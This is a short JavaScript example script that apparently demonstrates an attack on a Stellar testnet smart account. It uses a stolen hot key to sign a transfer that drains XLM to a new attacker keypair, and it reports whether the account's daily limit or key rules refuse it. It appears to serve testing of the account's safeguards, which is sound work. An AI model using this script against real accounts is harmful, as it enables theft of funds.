// Attack an account with nothing of ours: only the official Stellar SDK and the key from the page.
//   node examples/own-code.mjs <private key> <account> <XLM>
import {
  Address, Asset, BASE_FEE, Keypair, Networks, Operation, TransactionBuilder, authorizeEntry, nativeToScVal, rpc, xdr,
} from '@stellar/stellar-sdk';

const [secret, account, amount] = process.argv.slice(2);
const stolen = Keypair.fromSecret(secret);
const me = Keypair.random(); // pays the fee and receives the money
const server = new rpc.Server('https://soroban-testnet.stellar.org');
await fetch(`https://friendbot.stellar.org?addr=${me.publicKey()}`);

const pay = async (auth) => new TransactionBuilder(await server.getAccount(me.publicKey()), { fee: BASE_FEE, networkPassphrase: Networks.TESTNET })
  .addOperation(Operation.invokeContractFunction({
    contract: Asset.native().contractId(Networks.TESTNET),
    function: 'transfer',
    args: [new Address(account).toScVal(), new Address(me.publicKey()).toScVal(), nativeToScVal(BigInt(Math.round(amount * 1e7)), { type: 'i128' })],
    auth,
  })).setTimeout(60).build();

// The account expects the enum value Hot(<64-byte Ed25519 signature over the authorization payload>).
const sign = async (_preimage, payload) => ({
  signatureScVal: xdr.ScVal.scvVec([xdr.ScVal.scvSymbol('Hot'), xdr.ScVal.scvBytes(stolen.sign(payload))]),
});
const first = await server.simulateTransaction(await pay());
if (first.error) throw new Error('The network refused the call itself. Does the account hold that much?');
const auth = await Promise.all(first.result.auth.map((e) => authorizeEntry(e, sign, first.latestLedger + 50, Networks.TESTNET)));

const answer = await server.simulateTransaction(await pay(auth));
if (answer.error) {
  // The account's own error number: 3 = over the daily limit, 2 = not allowed with this key.
  const events = JSON.stringify(answer.events, (_, v) => (typeof v === 'bigint' ? String(v) : v));
  console.log(`Refused, account error ${/"contract":(\d+)/.exec(events)?.[1] ?? answer.error}`);
} else {
  const tx = rpc.assembleTransaction(await pay(auth), answer).build();
  tx.sign(me);
  const { hash } = await server.sendTransaction(tx);
  const { status } = await server.pollTransaction(hash, { attempts: 30 });
  console.log(`${status}: https://stellar.expert/explorer/testnet/tx/${hash}`);
}
